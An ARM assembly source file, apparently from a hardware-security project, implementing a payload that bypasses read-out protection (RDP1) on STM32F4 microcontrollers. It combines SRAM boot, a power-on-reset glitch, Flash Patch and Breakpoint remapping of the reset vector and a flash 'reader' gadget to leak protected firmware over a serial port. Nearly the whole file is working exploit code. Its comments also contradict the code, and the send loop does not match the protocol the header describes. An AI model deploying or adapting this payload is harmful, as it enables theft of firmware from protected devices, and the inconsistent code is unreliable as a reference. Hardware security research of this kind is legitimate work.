/*
 * STM32F4 (F405/F407/F427/F429...) RDP1 Bypass — BYPASS payload
 *
 * F4-specific port of stm32_payloads/f1/rdp_bypass.S. Same launch contract and
 * host protocol as the F1 BYPASS payload, so target_power_bypass() drives it
 * unchanged via the per-family payload descriptor.
 *
 * Launch (identical to F1 BYPASS): host writes this payload to SRAM over SWD,
 * sets BOOT0=1/BOOT1=1, POR-glitches so the chip SRAM-boots and slides down the
 * NOP sled into stage 1 (which configures the FPB), then BOOT0=0 + nRST makes
 * the CPU flash-boot with the FPB redirecting the reset vector into stage 2.
 *
 * KEY F4 DIFFERENCE vs F1: on F1, stage 2 (running from SRAM) can read flash
 * directly under RDP1. On F4 the flash controller blocks reads unless the PC is
 * in the flash address range, so stage 2 CANNOT do a plain `ldr` from flash.
 * We therefore use the FPB "reader" trick (as in the F1 diag payload): a 2nd
 * FPB comparator remaps an instruction fetch at 0x08000100 to a tiny reader in
 * SRAM (`ldr r0,[r0]; bx lr`). Calling `blx 0x08000101` runs that reader with
 * PC in flash range, so the flash controller permits the data read.
 *
 * Loaded at 0x20000000 (SRAM-boot aliases SRAM to 0x00000000, so the vector
 * table must sit at 0x20000000 — same as the F1 BYPASS payload). If the F4
 * SRAM-boot path turns out to need a different base (e.g. the 0x20004000 the
 * bootloader-Go scripts use), change load_base in the descriptor AND the
 * absolute addresses below together.
 *
 * F4 peripheral map: RCC @ 0x40023800 (AHB1ENR +0x30, APB2ENR +0x44),
 * GPIOA @ 0x40020000 (MODER/AFR model), USART1 @ 0x40011000, PA9 = TX (AF7),
 * BRR = 0x8B for 115200 baud at the 16 MHz HSI (F4 reset default clock).
 *
 * Protocol: "RDP1" + CPUID (4 bytes LE) + continuous flash bytes (LE words).
 */
.syntax unified
.thumb
.cpu cortex-m4

.section .text

/* ========== Vector table (loaded at 0x20000000) ========== */
.word 0x20005000          /* Initial SP (top of 20KB) */
.word nop_sled + 1        /* Reset vector -> NOP sled */

/* NOP sled: 0x20000008 .. 0x200001FF (252 NOPs). Covers SRAM-boot entry.
 * 0x20000020 / 0x20000024 are inside the sled — stage 1 overwrites them with
 * the FPB remap slots (stage2 addr + reader function). */
nop_sled:
.rept 252
    nop
.endr

/* ========== STAGE 1: Configure FPB (runs from SRAM boot) ========== */
stage1_start:
    /* Write stage 2 thumb address to remap slot 0 (0x20000020) */
    ldr r0, =stage2_start + 1
    ldr r1, =0x20000020
    str r0, [r1]
    /* Also write stage2 ptr to the COMP6 remap slot 0x20000038 (= REMAP base
     * 0x20000020 + comparator 6 * 4). Needed for the M4 literal comparator. */
    ldr r1, =0x20000038
    str r0, [r1]
    /* Reader-trick gadget into COMP1 remap slot 0x20000024: `ldr r0,[r0]; bx lr`
     * = 0x6800,0x4770 -> LE word 0x47706800. COMP1 (below) matches a flash
     * instruction fetch at 0x08000100; `blx 0x08000101` runs this reader with PC
     * in flash range so the RDP1 flash controller permits the data read. */
    ldr r0, =0x47706800
    ldr r1, =0x20000024
    str r0, [r1]

    /* Configure FPB — COMP0 reset-vector remap ONLY (matches Joe Grand's
     * proven stm32-payload: only FP_CTRL/FP_REMAP/FP_COMP0 are set). The reader
     * trick (FP_COMP1 + blx to a flash address) is unnecessary and — with an
     * enabled flash-address comparator live during the RDP1 flash-boot — appears
     * to break the launch (no stage-2 header at RDP1). Once stage 2 is entered
     * via the reset-vector remap after a FLASH boot, the MCU "thinks it is
     * executing from flash", so a DIRECT ldr is permitted even under RDP1. */
    ldr r0, =0xE0002000    /* FPB base */
    movs r1, #3            /* FP_CTRL: ENABLE + KEY */
    str r1, [r0, #0]
    movs r1, #0x20         /* FP_REMAP: remap base 0x20000020 (bits[28:5]) */
    str r1, [r0, #4]
    movs r1, #0x05         /* FP_COMP0: ENABLE + match addr 0x04 (reset vector) */
    str r1, [r0, #8]
    ldr r1, =0x00000101    /* FP_COMP1: ENABLE + match alias 0x00000100 (FPB range!) */
    str r1, [r0, #0x0C]
    /* FP_COMP6 (FPB base + 0x20): Cortex-M4 literal comparator, ENABLE + match
     * addr 0x04. The M4 fetches the reset vector as a DCode DATA access, which
     * only the literal comparators (COMP6/COMP7) match — COMP0 (instruction)
     * alone does NOT catch it, so the redirect never fired at RDP1. */
    movs r1, #0x05         /* FP_COMP6: ENABLE + match addr 0x04 (literal) */
    str r1, [r0, #0x20]

    /* Infinite loop — wait for host to switch BOOT0 and pulse nRST */
stage1_wait:
    b stage1_wait

/* ========== STAGE 2: LD2 on, FPB re-arm, USART1 "RDP1" forever =========== */
.align 2
stage2_start:
    ldr sp, =0x20005000
    /* FIRST: disable interrupts and point VTOR at SRAM. An enabled IRQ firing
     * while VTOR=0 (flash, erased at RDP1) vectors to 0xFFFFFFFF -> PC 0xFFFFFFFE
     * (the "hang"). CPSID i + VTOR=SRAM removes that. */
    cpsid i
    ldr r0, =0xE000ED08
    ldr r1, =0x20000000
    str r1, [r0]
    /* progress marker 1: entered stage2 */
    ldr r7, =0x20007F10
    movs r0, #1
    str r0, [r7]

    /* Re-arm FPB (lolwheel does this in stage2) so the remap is definitely live. */
    ldr r0, =0xE0002000
    movs r1, #3
    movs r2, #0x20
    movs r3, #0x05
    stm r0!, {r1, r2, r3}          /* FP_CTRL, FP_REMAP, FP_COMP0 */

    /* Install HardFault -> fault_h in the SRAM vector table, VTOR->SRAM, IRQs on. */
    ldr r0, =fault_h + 1
    ldr r1, =0x2000000C
    str r0, [r1]
    ldr r0, =0xE000ED08
    ldr r1, =0x20000000
    str r1, [r0]
    cpsie if
    movs r0, #2            /* mark 2: FPB rearm + VTOR done */
    str r0, [r7]

    /* GPIOA clock */
    ldr r0, =0x40023830
    ldr r1, [r0]
    orrs r1, r1, #1
    str r1, [r0]
    /* USART1 clock */
    ldr r0, =0x40023844
    ldr r1, [r0]
    orr r1, r1, #0x10
    str r1, [r0]
    movs r3, #2000
1:  subs r3, #1
    bne 1b
    /* PA5 output (LD2); PA9 AF */
    ldr r0, =0x40020000
    ldr r1, [r0]
    bic r1, r1, #(0x3 << 10)
    orr r1, r1, #(0x1 << 10)
    bic r1, r1, #(0x3 << 18)
    orr r1, r1, #(0x2 << 18)
    str r1, [r0]
    ldr r0, =0x40020024
    ldr r1, [r0]
    bic r1, r1, #(0xF << 4)
    orr r1, r1, #(0x7 << 4)
    str r1, [r0]
    /* LD2 on */
    ldr r0, =0x40020014
    movs r1, #(1 << 5)
    str r1, [r0]
    movs r0, #3            /* mark 3: GPIO/LD2 done */
    str r0, [r7]
    /* USART1 8N1 115200 @16MHz (BRR=0x8B), UE|TE */
    ldr r0, =0x40011008
    movs r1, #0x8B
    str r1, [r0]
    ldr r0, =0x4001100C
    movw r1, #0x2008
    str r1, [r0]
    ldr r4, =0x40011000
    movs r0, #4            /* mark 4: USART configured */
    str r0, [r7]
send_loop:
    /* read one word from flash 0x08000000 and send its bytes; also blink LD2.
     * Direct ldr (stage2 entered via FPB flash-boot redirect). */
    ldr r0, =0x40020018    /* BSRR: LD2 on */
    movs r1, #(1 << 5)
    str r1, [r0]
    ldr r5, =0x08000000
    ldr r6, =0x00000101    /* FPB reader via ALIAS 0x100 (FPB matches 0x00000100) */
    mov r0, r5
    blx r6                 /* r0 = flash word via reader (PC in flash range) */
    mov r0, r0
    bl uart_send_byte      /* low byte */
    ldr r2, =300000
2:  subs r2, #1
    bne 2b
    ldr r0, =0x40020018    /* LD2 off */
    movs r1, #(1 << 21)
    str r1, [r0]
    /* send 0x42 marker */
    movs r0, #0x42
    bl uart_send_byte
    ldr r2, =300000
3:  subs r2, #1
    bne 3b
    b send_loop

/* fault handler (reached only via HardFault vector) */
fault_h:
    /* Report fault over UART: 'F' 'A' 'U' 'L' then CFSR (4) + BFAR (4), little-endian,
     * then spin. r4=USART1 base is already set. This shows up on the scope so we
     * can read the fault cause in-band (no SWD, which resets the core). */
    movs r0, #0x46         /* 'F' */
    bl uart_send_byte
    movs r0, #0x41         /* 'A' */
    bl uart_send_byte
    movs r0, #0x55         /* 'U' */
    bl uart_send_byte
    movs r0, #0x4C         /* 'L' */
    bl uart_send_byte
    ldr r6, =0xE000ED28    /* CFSR */
    ldr r3, [r6]
    bl send_word
    ldr r6, =0xE000ED38    /* BFAR */
    ldr r3, [r6]
    bl send_word
    movs r0, #0x2E         /* '.' */
    bl uart_send_byte
fh_spin:
    b fh_spin


/* ========== Send word in r3 (4 bytes LE); clobbers r0-r2 ========== */
send_word:
    push {lr}
    mov r0, r3
    bl uart_send_byte
    lsrs r0, r3, #8
    bl uart_send_byte
    lsrs r0, r3, #16
    bl uart_send_byte
    lsrs r0, r3, #24
    bl uart_send_byte
    pop {pc}

/* ========== UART helper (r4 = USART1 base) ========== */
uart_send_byte:
    and r0, r0, #0xFF
    ldr r2, =200000        /* bounded TXE wait: don't hang forever if TXE sticks */
1:  ldr r1, [r4]          /* USART1_SR */
    tst r1, #0x80          /* TXE */
    bne 2f
    subs r2, #1
    bne 1b
2:  str r0, [r4, #4]      /* USART1_DR */
    bx lr

.pool
